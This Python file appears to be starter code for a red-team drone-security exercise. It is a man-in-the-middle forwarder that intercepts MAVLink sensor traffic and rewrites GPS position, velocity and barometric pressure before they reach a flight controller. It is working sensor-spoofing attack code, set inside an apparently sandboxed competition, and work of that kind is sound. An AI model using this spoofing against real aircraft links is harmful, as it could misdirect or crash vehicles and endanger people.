"""The red starter forwarder: a man-in-the-middle on the sensor bus.

Every reading from the simulator passes through here on its way to the flight
controller, and you may emit an edited copy. This starter delegates the edit to
the spoofer kit (demo/red/spoofer.py) and is steered by attack.json, which
attack.py writes. The organizer's arbiter rebuilds the FC's stream from the
originals and independently bounds whatever you send, so you can explore freely.

Replace this forwarder (in the tmux `link` session) with your own to craft a
custom attack -- import Spoofer, or write the field edits yourself.
"""
import argparse
import socket
import struct
import threading
import time
from pathlib import Path

from pymavlink.dialects.v20 import common as mavlink

try:
    from .spoofer import Spoofer
except ImportError:
    from spoofer import Spoofer


class Forwarder:
    """Edits the sensor stream per the current attack.json via the spoofer kit."""

    def __init__(self, control='/workspace/attack.json'):
        self.control = Path(control)
        self.spoofer = Spoofer()
        self.parser = mavlink.MAVLink(None)
        self.parser.robust_parsing = True
        self.encoder = mavlink.MAVLink(None)
        self.last_check = 0.0

    def update(self):
        now = time.monotonic()
        if now - self.last_check >= .1:
            self.last_check = now
            self.spoofer.load(self.control)

    def process(self, data):
        self.update()
        out = bytearray()
        for msg in self.parser.parse_buffer(data) or []:
            raw = bytes(msg.get_msgbuf())
            if msg.get_header().incompat_flags & 1:        # signed frames: never touched
                out.extend(raw)
                continue
            try:
                changed = False
                if msg.get_type() == 'GPS_INPUT':
                    fix = {'lat': msg.lat, 'lon': msg.lon, 'vn': msg.vn, 've': msg.ve}
                    lat, lon, vn, ve = self.spoofer.edit_gps(fix, msg.time_usec)
                    if (lat, lon, vn, ve) != (msg.lat, msg.lon, msg.vn, msg.ve):
                        msg.lat, msg.lon = lat, lon
                        if not msg.ignore_flags & 8:        # leave an invalid horizontal velocity alone
                            msg.vn, msg.ve = vn, ve
                        changed = True
                elif msg.get_type() == 'HIL_SENSOR' and msg.id == 0 and msg.fields_updated & 0x200:
                    pressure = self.spoofer.edit_pressure(msg.abs_pressure)
                    if pressure != msg.abs_pressure:
                        msg.abs_pressure = pressure
                        changed = True
                if changed:
                    self.encoder.seq = msg.get_seq()
                    self.encoder.srcSystem = msg.get_srcSystem()
                    self.encoder.srcComponent = msg.get_srcComponent()
                    out.extend(msg.pack(self.encoder))
                else:
                    out.extend(raw)
            except (ValueError, OverflowError, struct.error):
                out.extend(raw)
        return bytes(out)


def session(bridge, fc, control="/workspace/attack.json"):
    engine = Forwarder(control)

    def forward(src, dst, rewrite):
        try:
            while data := src.recv(65536):
                dst.sendall(engine.process(data) if rewrite else data)
        except (OSError, ValueError, OverflowError) as error:
            print('Link ended:', error, flush=True)
        finally:
            for s in (src, dst):
                try:
                    s.shutdown(socket.SHUT_RDWR)
                except OSError:
                    pass
                s.close()
    threads = [threading.Thread(target=forward, args=(bridge, fc, True)),
               threading.Thread(target=forward, args=(fc, bridge, False))]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()


def main():
    p = argparse.ArgumentParser()
    p.add_argument('--listen', type=int, default=15762)
    p.add_argument('--target', default='sensor-ingress:5762')
    args = p.parse_args()
    host, port = args.target.rsplit(':', 1)
    with socket.create_server(('0.0.0.0', args.listen)) as server:
        print(f'forwarder listening {args.listen} -> {args.target}', flush=True)
        while True:
            bridge, _ = server.accept()
            while True:
                try:
                    fc = socket.create_connection((host, int(port)), timeout=3)
                    break
                except OSError:
                    time.sleep(1)
            for sock in (bridge, fc):
                sock.settimeout(None)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            session(bridge, fc)


if __name__ == '__main__':
    main()
